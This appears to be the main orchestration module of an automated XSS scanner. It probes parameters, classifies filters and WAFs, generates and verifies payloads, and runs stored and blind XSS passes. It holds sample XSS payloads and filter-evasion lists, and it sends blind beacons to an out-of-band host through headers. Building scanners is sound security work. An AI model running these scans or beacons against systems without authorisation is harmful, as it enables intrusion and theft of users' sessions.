"""Main scan orchestrator - adaptive, evidence-driven XSS engine.

Scan loop per parameter
-----------------------
1. **Canary**       inject a unique token, confirm it comes back at all.
2. **Char probe**   measure which characters survive and which get mangled.
3. **Context**      run the HTML5 state machine on the reflection window.
4. **Filters/WAF**  classify the encoding/filtering chain and CSP.
5. **Generate**     context templates + WAF playbook + char-survival pruning.
6. **Verify**       structural evidence, then browser confirmation with the
                    unique marker embedded in every payload (causal proof).
7. **Escalate**     if nothing fires: retry with double-encoded / entity
                    layers, then a WAF-specific profile - only when the
                    diagnosis says a filter is actually in the way.
"""

from __future__ import annotations

import asyncio
import hashlib
import html
import json
import re
import secrets
import time
from typing import Dict, List, Optional, Tuple
from urllib.parse import parse_qsl, quote, urlencode, urljoin, urlparse, urlunparse
from colorama import Fore, Style, init as colorama_init

from intellixss import __version__
from intellixss.analysis.charprobe import (
    analyze_char_probe,
    analyze_char_probe_at,
    build_probe_string,
    measure_single_char,
    reflect_offset,
    single_char_probe,
)
from intellixss.analysis.context import analyze_marker
from intellixss.analysis.angular import (
    charat_payloads,
    compile_only,
    mark_angular_payload,
)
from intellixss.analysis.filters import analyze_csp, classify_filters, detect_waf
from intellixss.analysis.static_dom import (
    analyze_dom_flows,
    angular_template_finding,
    dom_source_finding,
    fragment_dom_finding,
    source_seed,
)
from intellixss.auth import build_auth_cookies, build_auth_headers, form_login
from intellixss.config import Config
from intellixss.discovery.targets import (
    discover_targets,
    extract_links,
    fetch_page_scripts,
)
from intellixss.http.client import (
    HttpClient,
    _UNSAFE_METHODS as UNSAFE_METHODS,
    set_hash_query_param,
    writes_allowed,
)
from intellixss.models import (
    BlockDiagnosis,
    BlockReason,
    CharProbeResult,
    ContextAnalysis,
    FilterType,
    InjectionContext,
    ProbeOutcome,
    ScanResult,
    ScanTarget,
    XSSFinding,
    mark_of,
)
from intellixss.payloads.blind import (
    beacon_url,
    build_blind_payloads,
    normalize_oob,
)
from intellixss.payloads.generator import generate_payloads, make_marker
from intellixss.payloads.waf_profiles import get_waf_payloads
from intellixss.plugins.graphql_xss import scan_graphql_xss
from intellixss.plugins.header_xss import scan_header_xss
from intellixss.plugins.json_xss import scan_json_xss
from intellixss.plugins.redirect_xss import scan_redirect_xss
from intellixss.plugins.stored_xss import (
    scan_client_stored,
    scan_server_stored,
    scan_stored_auto,
)
from intellixss.plugins.upload_xss import scan_upload_xss
from intellixss.scanner.cleanup import clean_written, cleanup_summary, delete_url_from_response
from intellixss.verify.browser import BrowserConfirmer
from intellixss.verify.check import evaluate_response

colorama_init(autoreset=True)

# Fields that behave like stored content when posted.
_STORE_LIKE = {
    "content", "message", "comment", "body", "text", "post", "description", "bio",
}

# Fields whose value drives the request rather than the stored content: sending
# a canary through them invalidates the submission (bad token, unknown record)
# instead of testing whether the value comes back rendered.
_STRUCTURAL_FIELDS = {
    "csrf", "_token", "token", "authenticity_token", "__requestverificationtoken",
    "nonce", "id", "postid", "itemid", "userid", "recordid", "captcha",
}

# Tags whose parsing rules let a *permitted* element open a context where a
# blocked one becomes reachable again. ``<math>`` and ``<svg>`` switch the tree
# builder to a foreign-content mode where ``<mglyph>``/``<style>`` are special,
# so a filter that blocks ``<img>`` but not ``<math>`` is defeated by nesting.
_BREAKOUT_PARENTS = ["math", "svg", "mtext", "mi", "mglyph", "table", "style"]

# Event handlers, in the order they are worth testing. The list is deliberately
# long and includes recently shipped events: filters are written against the
# handlers the author knew about, so the newest ones are the most likely to be
# missing from the blocklist.
# Prefix that makes a rejected value acceptable to a URL-validating field
# while keeping it verbatim for the sink behind that validation.
_URL_SHAPE = "http://ixv.example/{value}"

# Named entities for the delimiters a backslash-escaping app still forwards.
# Measured rather than assumed: ``&apos;`` reaches the handler as a bare quote
# where ``&#39;`` and ``&#x27;`` are dropped outright.
_CHAR_ENTITY = {"'": "&apos;", '"': "&quot;"}

# Values worth re-sending inside a URL when a field rejects them. This is the
# shape a person types into a "Website" box: a character probe, a canary, a
# hostname. A value that already carries markup is not a link mistake - the
# field is rejecting the payload itself - so wrapping it only spends a request.
_INJECTABLE_PROBE = re.compile(r"^[\w.\-/]*$")

# Wall clock for the whole stored pass on one target. The pass drives a browser
# through store probes whose individual steps are bounded, but they run while
# the reflected scan waits for the result lock - so a page that stalls one of
# them stalls the scan. Past this the pass is abandoned and the scan continues.
_STORED_PASS_SECONDS = 180.0

# Subresource paths that never render a stored record - excluded from the pages
# the stored pass re-reads for its marker, so the budget is spent on documents.
_SKIP_RENDER_EXT = re.compile(
    r"\.(?:png|jpe?g|gif|webp|svg|ico|css|js|mjs|woff2?|ttf|eot|map|json|xml|"
    r"pdf|zip|gz|mp4|webm|mp3|wav)(?:$|\?)",
    re.I,
)

# Wall clock for one browser confirmation. The confirmer carries an internal
# deadline, but only once the coroutine starts; a browser that is already
# wedged (a page that never finishes loading, a transport that stopped
# answering) leaves the caller waiting forever. This is the outer backstop.
_CONFIRM_DEADLINE = 45.0

# Navigations kept in hand for evidence-backed confirmations when a scan also
# probes client-side routes. A route probe is speculative - the bundle proves
# the router reads the key, not that the value reaches markup - while a stored
# sink was written and read back before the browser is asked to run it. When
# the per-host budget runs out, evidence-backed confirmations are the ones that
# must still happen, so a speculative probe stops before touching the reserve.
_CLIENT_ROUTE_RESERVE = 4

# Times one route key may be probed in the browser before the scan leaves it
# alone. Each probe costs a navigation on a host whose whole budget is twelve,
# and the bundle can name eight routes: a dead route asked once is a fair guess,
# asked eight times it is what leaves the sink behind them with nothing. A
# proven route still gets its confirmation through the reflected pass; this only
# bounds the guess.
_ROUTE_ATTEMPT_ALLOWANCE = 1



async def guarded_send(client, config: Config, method: str, url: str, body) -> bool:
    """Send one request if the scan may, and report whether it was sent.

    This is the caller-visible companion to the client's own gate, for code
    that wants to know *why* nothing was written. The client still refuses an
    unsafe method on a read-only scan even if a caller forgets this, so the
    guarantee does not depend on every call site being correct.
    """
    if method.upper() in UNSAFE_METHODS and not writes_allowed(config):
        return False
    await client.request(method, url, data=body)
    return True


def _probe_reserve(browser, url: str) -> int:
    """Navigations a route probe must leave untouched on *url*'s host.

    The probe is a guess; the confirmations that follow are evidence. Keeping a
    fixed number of slots for the evidence is only sane while the host has more
    than that to begin with, so the floor is taken as the smaller of the
    configured reserve and half of what is left. Reserving everything would let
    the guesses spend the budget the reserve was meant to save.
    """
    left = browser.budget_left(url)
    if left <= 0:
        return 0
    return max(1, min(_CLIENT_ROUTE_RESERVE, left // 2))


def route_probe_payload(marker: str) -> str:
    """The payload a client route is probed with.

    The fragment never reaches the server, but the component it lands in can
    still send the value on: the tracking page asks an API for the id it was
    given, and that API builds a server-side expression around it. A handler
    written with ``'…'`` in the payload ends that expression and the answer is a
    500, so the sink is never rendered and an executing route reports clean.
    The marker is ours, so it moves to a template literal, which the same
    expression builder takes verbatim.
    """
    return f"<img src=x onerror=alert(`{marker}`)>"

_EVENT_CANDIDATES = [
    "onfocus", "onmouseover", "onpointerover", "onanimationstart",
    "ontoggle", "onbeforetoggle", "onscrollend", "onanimationiteration",
    "ontransitionend", "onpagereveal", "onsecuritypolicyviolation",
    "oncontentvisibilityautostatechange", "onauxclick", "onclick", "onbegin",
]

# Some handlers are not attributes of an arbitrary element: they fire on an
# *animator* nested inside its container, and only when the animation has a
# target to act on. Declaring them on the container, or on a bare animator
# outside it, leaves dead code that looks exactly like a blocked handler.
# Mapping a container to the children that can run inside it lets the
# allowlist probe the element the browser will actually animate.
_SVG_ANIMATORS = ("animatetransform", "animate")
_NESTED_ANIMATOR_EVENTS = {"onbegin", "onend", "onrepeat"}

# Tag elements that are cheap to probe: no side effects, valid nearly anywhere.
_TAG_CANDIDATES = [
    "xss", "svg", "math", "img", "details", "a", "body", "input", "iframe",
    "video", "audio", "marquee", "object", "template", "animatetransform",
]

# Filters that justify escalating to higher encoding layers.
_ENCODING_FILTERS = {
    FilterType.HTML_ENCODE,
    FilterType.URL_ENCODE,
    FilterType.JS_ENCODE,
    FilterType.STRIP_TAGS,
    FilterType.STRIP_EVENTS,
    FilterType.STRIP_SCRIPT,
    FilterType.BLOCK_ANGLE,
}

# Filters that justify loading a WAF-specific payload profile.
_WAF_FILTERS = {f for f in FilterType if f.value.startswith("waf_")} - {
    FilterType.WAF_GENERIC
}


class Scanner:
    def __init__(self, config: Optional[Config] = None):
        self.config = config or Config()
        self.browser = BrowserConfirmer(self.config, log=self._log)
        self._client_stored_done: set = set()
        # Learned once per scan: which element and which handler this target
        # accepts. Re-probing them for every parameter repeats the same answer.
        self._allowlist_tags: str = ""
        self._allowlist_handler: str = ""
        self._source_dom_done: set = set()
        self._seen_keys: set = set()
        # How many times each route key was probed in the browser, keyed by
        # (host, parameter). A navigation is spent per attempt, not per key, so
        # the count is what bounds the guesses on a small budget.
        self._route_attempts: Dict[Tuple[str, str], int] = {}
        self._mute = False
        # Presentation, when a terminal is attached (``ui.ScanView``). Without
        # one the scanner writes its own plain log lines.
        self.view = None
        # The scan in progress, so a caller that is interrupted keeps what was
        # already found.
        self.result: Optional[ScanResult] = None
        # CSP read per page during a scan, so the confirmer can skip a browser
        # navigation that a strict, enforced policy makes impossible instead of
        # waiting out the timeout. Reset per scan. ``self._client`` is the live
        # HTTP client, held only for the duration of a scan so helpers can read
        # a page's headers lazily.
        self._csp_by_page: Dict[str, object] = {}
        self._client = None
        # Findings whose browser confirmation was skipped because their own page
        # carries an enforced strict CSP; reclassified to CSP-mitigated leads.
        self._csp_gated_ids: set = set()

    # ------------------------------------------------------------------
    # top level
    # ------------------------------------------------------------------

    async def scan(self, target_url: str) -> ScanResult:
        result = self.result = ScanResult(target_url=target_url)
        result.stats.started_at = time.monotonic()
        self._csp_by_page = {}
        self._client = None
        self._csp_gated_ids = set()
        self._log(f"IntelliXSS v{__version__} - scanning {target_url}", "title")
        self._log(
            f"workers={self.config.workers}  rate={self.config.rate_limit}/s  "
            f"browser={'on' if self.config.use_browser else 'off'}  "
            f"deep={'on' if self.config.deep else 'off'}  "
            f"aggressive={'on' if self.config.aggressive else 'off'}",
            "info",
        )

        auth_headers, auth_cookies = await self._auth_setup(target_url, result)

        if self.config.use_browser:
            result.browser_available = await self.browser.start()
            # An SPA scopes its session to the store, not to a cookie: the token
            # arrives as a bearer header and the page only sees it once it is in
            # ``localStorage``. Handing it to the browser here means every later
            # confirmation runs with the same identity the HTTP client uses.
            bearer = auth_headers.get("Authorization", "")
            if bearer.lower().startswith("bearer "):
                try:
                    self.browser.set_storage({"token": bearer.split(" ", 1)[1].strip()})
                except Exception:
                    pass
            # A cookie session is carried the same way: the page the scan was
            # given access to is the page a confirmation has to open. A later
            # form login merges into this jar rather than replacing it.
            if auth_cookies:
                try:
                    self.browser.set_cookies(auth_cookies)
                except Exception:
                    pass

        try:
            async with HttpClient(
                self.config, extra_headers=auth_headers, cookies=auth_cookies
            ) as client:
                self._client = client
                if self.view:
                    self.view.requests = lambda: client.requests
                status, body, headers, final_url = await client.request("GET", target_url)
                if status < 400 and _is_login_redirect(target_url, final_url):
                    # No credential was configured, but the site answered with
                    # its login form. A sink behind that form is invisible to an
                    # anonymous crawl, so the account named on the form is used
                    # when one was supplied and the session is carried into both
                    # the HTTP client and the browser from here on.
                    if await self._auto_login(client, target_url, final_url, result):
                        status, body, headers, final_url = await client.request(
                            "GET", target_url
                        )
                if status == 0:
                    result.errors.append(client.last_error or "The target did not answer.")
                    result.diagnoses.append(
                        BlockDiagnosis(
                            reason=BlockReason.NETWORK_ERROR,
                            status=0,
                            detail="Initial request failed",
                        )
                    )
                    self._log(f"network error reaching {target_url}", "debug" if self.view else "error")
                    return result

                waf_filters, waf_name, signals = detect_waf(headers, body, status)
                result.waf = waf_name
                csp = analyze_csp(headers)
                self._csp_by_page[_csp_page_key(target_url)] = csp
                if final_url:
                    self._csp_by_page.setdefault(_csp_page_key(final_url), csp)
                if waf_name:
                    self._log(
                        f"Web application firewall detected: {waf_name}", "warn"
                    )
                    result.diagnoses.append(
                        BlockDiagnosis(
                            reason=BlockReason.NONE,
                            status=status,
                            detail=f"WAF fingerprint: {waf_name}",
                            signals=signals,
                        )
                    )
                if csp and csp.enforced_strict:
                    self._log(
                        "Strict CSP: the browser will block inline scripts and event handlers",
                        "warn",
                    )
                elif csp and csp.strict and csp.report_only:
                    self._log(
                        "The CSP is Report-Only: it logs violations but blocks nothing",
                        "warn",
                    )

                self._phase("Discovering inputs")
                crawled_pages: set = set()
                out_of_scope: set = set()
                targets = await discover_targets(
                    client,
                    target_url,
                    self.config,
                    pages_out=crawled_pages,
                    out_of_scope=out_of_scope,
                )
                result.skipped_scope = sorted(out_of_scope)
                self._log(f"{len(targets)} injectable target(s) discovered", "info")

                if targets:
                    inputs = sum(len(t.params) for t in targets)
                    self._phase(f"Testing {inputs} input{'' if inputs == 1 else 's'}", inputs)
                sem = asyncio.Semaphore(max(1, self.config.workers))
                lock = asyncio.Lock()

                async def _one(t: ScanTarget) -> None:
                    async with sem:
                        async with lock:
                            result.targets_tested += 1
                        await self._scan_target(client, t, result, waf_filters, lock)
                        if self.view:
                            self.view.advance()

                await asyncio.gather(*[_one(t) for t in targets])

                # The stored pass comes before the page stages, not after. A
                # sink it finds has already been written and read back on the
                # wire, and the browser is only asked to execute what is
                # known to be there. The page stages that follow are guesses
                # about sources a URL cannot drive - a route the bundle
                # suggests, a value read from ``localStorage`` - and on a small
                # per-host budget a handful of them is enough to leave the
                # proven sink with nothing. Evidence goes first; the guesses
                # take what is left, inside the reserve.
                # Stored XSS often surfaces on a *different* page from the one
                # that takes the write - a comment posted to /comment appears on
                # /posts, the article, a moderation view. Collect the same-origin
                # pages this document links to (and the discovered GET targets)
                # so the stored pass can look for its marker there, not only on
                # the form's own page. This is what a human does by hand and what
                # a tool without it (XSStrike) and one needing an explicit
                # --trigger (Dalfox) cannot do automatically.
                render_pages = self._stored_render_pages(target_url, body, targets)
                # Pages the crawl reached (a /posts listing with no parameter of
                # its own among them) are also places a stored record surfaces.
                for pg in sorted(crawled_pages):
                    if pg not in render_pages:
                        render_pages.append(pg)
                self._phase("Looking for stored XSS")
                await self._stored_pass(
                    client, target_url, targets, result, lock, render_pages
                )

                # Blind / out-of-band delivery. Opt-in (``--blind``). Beacons
                # are sent into every discovered point and recorded; none is a
                # finding, because execution happens where the operator's
                # collaborator sees it, not here.
                if self.config.blind_url:
                    await self._deliver_blind(
                        client, target_url, targets, result, lock
                    )

                # Sources the URL cannot drive are invisible to the ladder, so
                # the page is analysed directly for them. The document itself is
                # the unit: a sink reading ``localStorage`` or ``window.name``
                # belongs to the page, not to any injectable endpoint the
                # discovery found in its bundles - analysing a target list is
                # how this step used to miss every sink it existed for.
                if self.config.use_browser and self.browser.available:
                    self._phase("Checking the page's own scripts")
                    page_target = ScanTarget(
                        url=target_url,
                        method="GET",
                        params=[],
                        source="page",
                    )
                    await self._scan_source_dom(client, page_target, result, lock)

                if self.config.deep:
                    self._phase("Checking headers, redirects, APIs and uploads")
                    await self._deep_pass(client, target_url, body, result, lock)

                before = len(result.findings)
                result.findings = _dedupe_findings(result.findings)
                if before != len(result.findings):
                    self._log(
                        f"deduped findings: {before} -> {len(result.findings)}", "info"
                    )

                # A reflection that never executed in the browser, in a context
                # that needs inline script/handler/js-url execution, served on a
                # page whose own CSP forbids exactly that, is not exploitable as
                # it stands. Reclassify it from a vulnerability to a CSP-blocked
                # lead (moved to diagnoses, never silently dropped), so the
                # scanner does not report as XSS what the policy makes inert.
                # The CSP is read per finding from its own page, so a finding on
                # a page without CSP is untouched; browser-confirmed findings are
                # kept always (execution despite CSP is a real bypass).
                await self._reclassify_csp_blocked(client, result)

                # Cleanup has to run while the session is still open: it sends
                # its own requests, and a client whose session is closed asserts
                # on the first one, which is how the first version of this
                # silently failed on every writing scan.
                if client.written:
                    try:
                        rows = await clean_written(client)
                        result.cleanup = rows
                        summary = cleanup_summary(rows)
                        self._log(
                            f"cleanup - created={summary['records']} "
                            f"removed={summary['removed']} "
                            f"not cleanable={summary['uncleanable']}",
                            "info",
                        )
                    except BaseException as exc:  # must not lose the scan
                        detail = f"{type(exc).__name__}: {exc}".strip()
                        self._log(f"cleanup failed: {detail}", "warn")
                        result.errors.append(f"cleanup failed: {detail}")
        finally:
            await self.browser.stop()
            result.stats.finished_at = time.monotonic()
            # Counted where requests are sent. Per-stage tallies missed every
            # payload, crawl and stored request, and under-reported by half.
            if self._client is not None:
                result.stats.requests = self._client.requests
                result.stats.rate_limited = self._client.rate_limited

        confirmed = sum(1 for f in result.findings if f.browser_confirmed)
        if getattr(self.browser, "_spent", None):
            # A host that ran out of navigations is a fact about the run, not a
            # detail: it says which confirmations did not happen. Naming the
            # stages that took the slots is what makes the number actionable.
            for host, spent in self.browser._spent.items():
                parts = ", ".join(f"{k}={v}" for k, v in sorted(spent.items()))
                self._log(f"browser budget {host}: {parts}", "info")
        self._log(
            f"done - findings={len(result.findings)} "
            f"confirmed={confirmed}/{len(result.findings)} "
            f"targets={result.targets_tested} "
            f"requests={result.stats.requests} "
            f"in {result.stats.duration:.1f}s",
            "title",
        )
        return result

    # Headers an application commonly stores and later renders in a back-office
    # view - the classic blind-XSS delivery surface. Injected only with
    # ``--blind-header``; a value here reaches a human's browser, never the
    # scanner's.
    _BLIND_HEADERS = (
        "User-Agent",
        "Referer",
        "X-Forwarded-For",
        "X-Forwarded-Host",
        "X-Real-IP",
        "True-Client-IP",
        "X-Api-Version",
        "Origin",
    )

    async def _deliver_blind(
        self,
        client: HttpClient,
        target_url: str,
        targets: List[ScanTarget],
        result: ScanResult,
        lock: asyncio.Lock,
    ) -> None:
        """Deliver out-of-band beacon payloads and record each delivery.

        One correlation marker per injection point, so an OOB hit names the
        exact parameter (or header) that carried it. A delivery is recorded only
        when the request actually reached the server - a refused write returns
        the network-error shape, which is not a delivery. Nothing here is a
        finding: the scanner cannot observe the beacon fire, so it reports what
        it did (sent this, watch your listener), never a confirmation.
        """
        oob = self.config.blind_url
        base, _ = normalize_oob(oob)
        if not base:
            self._log(f"blind: ignoring unusable --blind target {oob!r}", "warn")
            return

        async def _record(url: str, parameter: str, method: str, via: str) -> int:
            marker = make_marker(secrets.token_hex(4))
            payloads = build_blind_payloads(oob, marker)
            if not self.config.aggressive:
                payloads = payloads[:6]
            delivered = False
            last_status = 0
            for p in payloads:
                try:
                    if via == "header":
                        st, _b, _h, _f = await client.request(
                            "GET", url, headers={parameter: p}
                        )
                    else:
                        st, _b, _h, _f = await client.inject(
                            url, parameter, p, method=method, base_data=None
                        )
                except Exception:
                    continue
                if st != 0:
                    delivered = True
                    last_status = st
            if delivered:
                async with lock:
                    result.blind_deliveries.append(
                        {
                            "url": url,
                            "parameter": parameter,
                            "method": method,
                            "via": via,
                            "oob": beacon_url(oob, marker),
                            "marker": marker,
                            "status": last_status,
                        }
                    )
            return 1 if delivered else 0

        count = 0
        seen: set = set()
        for t in targets:
            for param in t.params or []:
                key = (t.url.split("#")[0], t.method.upper(), param)
                if key in seen:
                    continue
                seen.add(key)
                count += await _record(t.url, param, t.method, "param")

        if self.config.blind_header:
            for name in self._BLIND_HEADERS:
                count += await _record(target_url, name, "GET", "header")

        if count:
            self._log(
                f"blind: delivered beacons to {count} point(s) at {base} "
                f"- watch your collaborator for the ixm… marker",
                "info",
            )
        else:
            self._log("blind: no injection point accepted a beacon", "warn")

    async def _page_csp(self, page_url: str):
        """CSP for *page_url*, read once per scan and cached.

        The confirmer and the end-of-scan reclassification share this so a page
        is fetched for its headers at most once. Fetched lazily through the live
        HTTP client held for the scan; a page whose headers cannot be read
        caches ``None`` and is treated as having no CSP (the safe default: it is
        confirmed/kept, never silently reclassified as mitigated).
        """
        key = _csp_page_key(page_url)
        if key in self._csp_by_page:
            return self._csp_by_page[key]
        csp = None
        client = self._client
        if client is not None and key:
            try:
                _st, _b, hdrs, _fin = await client.request("GET", page_url.split("#")[0])
                csp = analyze_csp(hdrs)
            except Exception:
                csp = None
        self._csp_by_page[key] = csp
        return csp

    async def _reclassify_csp_blocked(self, client: HttpClient, result: ScanResult) -> None:
        """Move unconfirmed inline-vector findings a strict CSP blocks to leads.

        Every reflected XSS finding relies on inline execution - a tag's script,
        an event handler, a ``javascript:`` URL, ``eval()``. A page served with
        an *enforced* strict CSP (``script-src``/``default-src`` without
        ``'unsafe-inline'``/``'unsafe-eval'``/``data:``/``*``) blocks all of
        those, so a payload the browser could not run there is not exploitable
        as it stands and is reclassified to a CSP-mitigated lead rather than
        reported as a vulnerability.

        Scope: a finding that is not browser-confirmed and is either a reflection
        the confirmer couldn't run, or one whose browser confirmation the CSP
        pre-gate skipped. A ``-Report-Only`` policy blocks nothing and never
        triggers this; a browser-confirmed finding is never touched (if it ran
        under the CSP, the policy was bypassed - a real finding); the CSP is read
        from each finding's own page, so one on a page without CSP is left alone.
        """
        candidates = [
            f for f in result.findings
            if not f.browser_confirmed
            and (f.verified_by == "reflection" or id(f) in self._csp_gated_ids)
        ]
        if not candidates:
            return
        blocked_ids = set()
        for f in candidates:
            page = f.url.split("#")[0]
            csp = await self._page_csp(page)
            if csp is not None and getattr(csp, "enforced_strict", False):
                blocked_ids.add(id(f))
                src = getattr(csp, "effective_script_src", "") or "'none'"
                result.diagnoses.append(
                    BlockDiagnosis(
                        reason=BlockReason.FILTERED_PAYLOAD,
                        detail=(
                            f"{f.parameter}: reflected in {f.context.value}, but the "
                            f"page's enforced Content-Security-Policy "
                            f"(script-src {src}) blocks inline execution - not "
                            f"exploitable as it stands"
                        ),
                        signals=["csp-strict"],
                        suggestion=(
                            "The reflection is live but the CSP blocks the payload's "
                            "vector; review for a CSP bypass (allowlisted origin with "
                            "a JSONP/gadget, 'strict-dynamic', a lax object/base-uri) "
                            "before treating it as XSS."
                        ),
                    )
                )
                self._log(
                    f"csp: reclassified {f.parameter} on {page[:60]} "
                    f"- enforced strict CSP blocks inline execution",
                    "info",
                )
        if blocked_ids:
            result.findings = [f for f in result.findings if id(f) not in blocked_ids]

    async def _auth_setup(
        self, target_url: str, result: ScanResult
    ) -> Tuple[dict, dict]:
        auth = self.config.auth
        auth_headers = build_auth_headers(auth)
        auth_cookies = build_auth_cookies(auth)
        if auth.login_url and auth.username:
            h, c, ok, detail = await form_login(
                self.config, auth, target_url, log=self._log
            )
            auth_headers.update(h)
            auth_cookies.update(c)
            if not ok:
                result.errors.append(f"auth_login:{detail}")
        return auth_headers, auth_cookies

    async def _auto_login(
        self,
        client: HttpClient,
        target_url: str,
        login_url: str,
        result: ScanResult,
    ) -> bool:
        """Log in through the form the site redirected us to.

        Two cases reach here. With credentials configured, the login simply
        happens now instead of at the guessed ``login_url``. Without them, the
        form is read for the account it advertises and the session is reused if
        the site accepts it - nothing is sent that the page did not already
        name.

        Returns True only when the page *after* login is no longer the login
        page, so a rejected password is reported rather than scanned as an
        anonymous session.
        """
        auth = self.config.auth
        username = auth.username
        password = auth.password
        if not username:
            return False
        status, page, _hdrs, _final = await client.request("GET", login_url)
        if status >= 400 or not page:
            return False
        fields = _form_fields(page)
        user_field = auth.username_field if auth.username_field in fields else _user_field(fields)
        pass_field = auth.password_field if auth.password_field in fields else _pass_field(fields)
        if not user_field or not pass_field:
            return False
        # Hidden inputs carry the token that proves the form was rendered, so
        # their value is reused verbatim. A blank submission is rejected as a
        # CSRF failure before the password is even looked at.
        data = dict(_hidden_values(page))
        data[user_field] = username
        data[pass_field] = password
        status, _body, _hdrs, after = await client.request("POST", login_url, data=data)
        if status >= 400:
            result.errors.append(f"auto_login:http_{status}")
            return False
        cookies = _jar_cookies(client)
        if _is_login_redirect(target_url, after):
            result.errors.append("auto_login:credentials_rejected")
            return False
        if cookies:
            # The browser gets the same session, otherwise every browser
            # confirmation would be made against the anonymous site and a sink
            # behind the login would be refuted for the wrong reason.
            try:
                self.browser.set_cookies(cookies)
            except Exception:
                pass

        self._log(f"session established at {urlparse(login_url).path}", "info")
        return True

    # ------------------------------------------------------------------
    # stored / deep passes
    # ------------------------------------------------------------------

    def _stored_render_pages(
        self, seed_url: str, body: str, targets: List[ScanTarget]
    ) -> List[str]:
        """Same-origin pages where a stored record might surface.

        The seed's own links plus the discovered GET pages, same-origin, minus
        subresources - bounded, because each becomes one extra read per write.
        A stored payload posted to one endpoint commonly renders on another of
        these, and feeding them to the stored pass is what lets it correlate the
        two without being told the render URL.
        """
        origin = urlparse(seed_url).netloc
        seen: set = set()
        pages: List[str] = []
        candidates = list(extract_links(body or "", seed_url))
        candidates += [
            t.url
            for t in targets
            if str(getattr(t, "method", "GET")).upper() in ("GET", "HEAD")
        ]
        for raw in candidates:
            u = (raw or "").split("#")[0]
            p = urlparse(u)
            if p.scheme not in ("http", "https") or p.netloc != origin:
                continue
            if _SKIP_RENDER_EXT.search(p.path):
                continue
            if u in seen:
                continue
            seen.add(u)
            pages.append(u)
            if len(pages) >= 20:
                break
        return pages

    async def _stored_pass(
        self,
        client: HttpClient,
        target_url: str,
        targets: List[ScanTarget],
        result: ScanResult,
        lock: asyncio.Lock,
        render_pages: Optional[List[str]] = None,
    ) -> None:
        # A form is a POST and the reflected pass already drove every one of
        # them on the page that carries it. An API sink is not a form:
        # ``PUT /rest/products/1/reviews`` is named only in the bundle and has
        # no page to submit, so it is reachable from here alone. Returning as
        # soon as one stored finding existed therefore let a single form sink
        # hide every API sink on the site.
        #
        # A read-only scan keeps the two browser stages, which drive the page
        # itself and write nothing to the server, and drops every request-based
        # write target. The HTTP client would refuse those anyway; dropping them
        # here is what keeps the pass from spending its wall clock on requests
        # that cannot be sent.
        writes = writes_allowed(self.config)
        if not writes:
            targets = [
                t
                for t in targets
                if str(getattr(t, "method", "GET")).upper() not in UNSAFE_METHODS
            ]
        stored_already = any(
            f.vulnerability_type.startswith("stored") for f in result.findings
        )
        if stored_already:
            targets = [
                t
                for t in targets
                if str(getattr(t, "method", "GET")).upper() not in ("GET", "HEAD", "OPTIONS", "POST")
            ]
            if not targets and not writes:
                return
        try:
            self._log(
                "stored XSS pass (API write targets)"
                if stored_already
                else "stored XSS pass (server + client-side forms)"
                + ("" if writes else " [read-only: page stages only]"),
                "info",
            )
            # The stored pass is a side quest. The browser-driven stages carry
            # their own deadlines, but the *whole* pass still runs while the
            # reflected scan is waiting on the lock that collects its findings,
            # so one wedged page is enough to stall the scan. The pass gets a
            # wall clock of its own and is abandoned past it.
            sf = await asyncio.wait_for(
                scan_stored_auto(
                    client,
                    target_url,
                    browser=self.browser,
                    # With the page stages already run, only the write targets
                    # are left. The browser is still needed: an API sink is
                    # confirmed by rendering the page that reads it back.
                    page_stages=not stored_already,
                    targets=targets,
                    render_pages=render_pages or [],
                    log=self._log,
                ),
                timeout=_STORED_PASS_SECONDS,
            )
            async with lock:
                for f in sf:
                    self._add(result, f)
        except asyncio.TimeoutError:
            self._log(
                f"stored pass exceeded {_STORED_PASS_SECONDS:.0f}s - moving on", "warn"
            )
        except Exception as e:  # never let a plugin kill the scan
            self._log(f"stored plugin error: {e}", "warn")

    async def _deep_pass(
        self,
        client: HttpClient,
        target_url: str,
        body: str,
        result: ScanResult,
        lock: asyncio.Lock,
    ) -> None:
        self._log("deep plugins: header, redirect, JSON, GraphQL, upload", "info")
        plugins = (
            (
                "header",
                scan_header_xss(
                    client,
                    target_url,
                    browser=self.browser,
                    max_payloads=min(8, self.config.max_payloads_per_param),
                    log=self._log,
                ),
            ),
            (
                "redirect",
                scan_redirect_xss(client, target_url, browser=self.browser, log=self._log),
            ),
            (
                "json",
                scan_json_xss(
                    client, target_url, html=body or "", browser=self.browser, log=self._log
                ),
            ),
            (
                "graphql",
                scan_graphql_xss(client, target_url, browser=self.browser, log=self._log),
            ),
            (
                "upload",
                scan_upload_xss(
                    client, target_url, html=body or "", browser=self.browser, log=self._log
                ),
            ),
        )
        for name, coro in plugins:
            try:
                findings = await coro
                async with lock:
                    for f in findings:
                        self._add(result, f)
            except Exception as e:
                self._log(f"{name} plugin error: {e}", "warn")

    # ------------------------------------------------------------------
    # per-target scanning
    # ------------------------------------------------------------------

    async def _scan_target(
        self,
        client: HttpClient,
        target: ScanTarget,
        result: ScanResult,
        baseline_waf: List[FilterType],
        lock: asyncio.Lock,
    ) -> None:
        method = str(target.method).upper()

        if method == "CLIENT":
            await self._scan_client_stored_target(target, result, lock)
            return

        for i, param in enumerate(target.params):
            # The caller counts the last one, once the whole target is done.
            if i and self.view:
                self.view.advance()
            if param in ("#fragment", "fragment", "#"):
                async with lock:
                    result.inputs_tested += 1
                await self._scan_fragment(client, target, result, lock)
                continue

            # Any submitted field can be stored and rendered elsewhere, not just
            # the ones whose name suggests a message body: a "website" field
            # comes back inside ``<a href="…">``. The stored pass is cheap - one
            # canary, one re-render - and it skips itself when nothing persists,
            # so the whole form is offered to it and the reflected pass keeps
            # running as the fallback.
            if method == "POST":
                if await self._scan_server_stored_target(
                    client,
                    target,
                    param,
                    result,
                    lock,
                    form_page=target.source_url or "",
                ):
                    # A *confirmed* stored record is answered. A form-derived
                    # target that persists nothing is still a field, and the
                    # page that renders it may reflect the parameter in its own
                    # query - `/my-account?email=` is exactly that page. So the
                    # reflected pass runs next unless a finding came back.
                    if any(
                        f.parameter == param
                        and f.vulnerability_type.startswith("stored")
                        for f in result.findings
                    ):
                        continue

            if method in UNSAFE_METHODS and not writes_allowed(self.config):
                # The client would refuse the request, and a refusal looks like
                # a network failure. It was not tested, and is reported as such.
                page = target.url.split("?")[0]
                async with lock:
                    if page not in result.skipped_writes:
                        result.skipped_writes.append(page)
                continue
            async with lock:
                result.inputs_tested += 1
            await self._scan_param(client, target, param, result, baseline_waf, lock)

    async def _js_url_finding(
        self,
        client: HttpClient,
        target: ScanTarget,
        param: str,
        result: ScanResult,
        lock: asyncio.Lock,
    ) -> bool:
        """Detect a value spliced into the code of a ``javascript:`` URL.

